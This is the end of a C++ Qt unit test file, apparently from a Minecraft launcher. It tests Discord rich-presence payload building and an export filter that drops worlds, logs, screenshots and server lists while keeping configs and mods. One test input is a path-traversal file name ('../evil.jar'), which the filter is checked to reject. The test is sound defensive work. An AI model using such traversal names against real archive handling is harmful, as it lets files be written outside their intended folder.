        QCOMPARE(actJson.value("details").toString(), QString("Playing Test Pack"));
        QCOMPARE(actJson.value("state").toString(), QString("1.21.1 • Fabric"));
        QCOMPARE(actJson.value("timestamps").toObject().value("start").toInteger(), qint64(1700000000));

        const QJsonObject clearPayload = DiscordRPC::buildSetActivityPayload(4242, std::nullopt, "nonce-2");
        QVERIFY(!clearPayload.value("args").toObject().contains("activity"));

        QVERIFY(!DiscordRPC::candidateSocketPaths().isEmpty());
    }

    void quickFriendExportFilter()
    {
        QVERIFY(QuickFriendExport::shouldExclude("saves/World/level.dat", {}));
        QVERIFY(QuickFriendExport::shouldExclude("logs/latest.log", {}));
        QVERIFY(QuickFriendExport::shouldExclude("crash-reports/crash-1.txt", {}));
        QVERIFY(QuickFriendExport::shouldExclude("screenshots/shot.png", {}));
        QVERIFY(QuickFriendExport::shouldExclude(".cache/temp.bin", {}));
        QVERIFY(QuickFriendExport::shouldExclude("servers.dat", {}));
        QVERIFY(QuickFriendExport::shouldExclude("../evil.jar", {}));
        QVERIFY(QuickFriendExport::shouldExclude("/abs/mods/a.jar", {}));
        QVERIFY(QuickFriendExport::shouldExclude("C:/mods/a.jar", {}));

        QVERIFY(!QuickFriendExport::shouldExclude("config/sodium.json", {}));
        QVERIFY(!QuickFriendExport::shouldExclude("defaultconfigs/forge.toml", {}));
        QVERIFY(!QuickFriendExport::shouldExclude("options.txt", {}));
        QVERIFY(!QuickFriendExport::shouldExclude("mods/a.jar", {}));
        QVERIFY(!QuickFriendExport::shouldExclude("mods/b.jar.disabled", {}));
        QVERIFY(!QuickFriendExport::shouldExclude("shaderpacks/c.zip", {}));

        const QSet<QString> skipped{ QStringLiteral("mods/a.jar") };
        QVERIFY(QuickFriendExport::shouldExclude("mods/a.jar", skipped));
        QVERIFY(!QuickFriendExport::shouldExclude("mods/b.jar", skipped));
        QVERIFY(!QuickFriendExport::isLinkableContent("mods/readme.txt"));

        QVERIFY(QuickFriendExport::estimateMrpackSize(10, 1000, 0) < QuickFriendExport::estimateMrpackSize(10, 1000, 5000));
    }
};

QTEST_GUILESS_MAIN(SecurityTest)

#include "Security_test.moc"
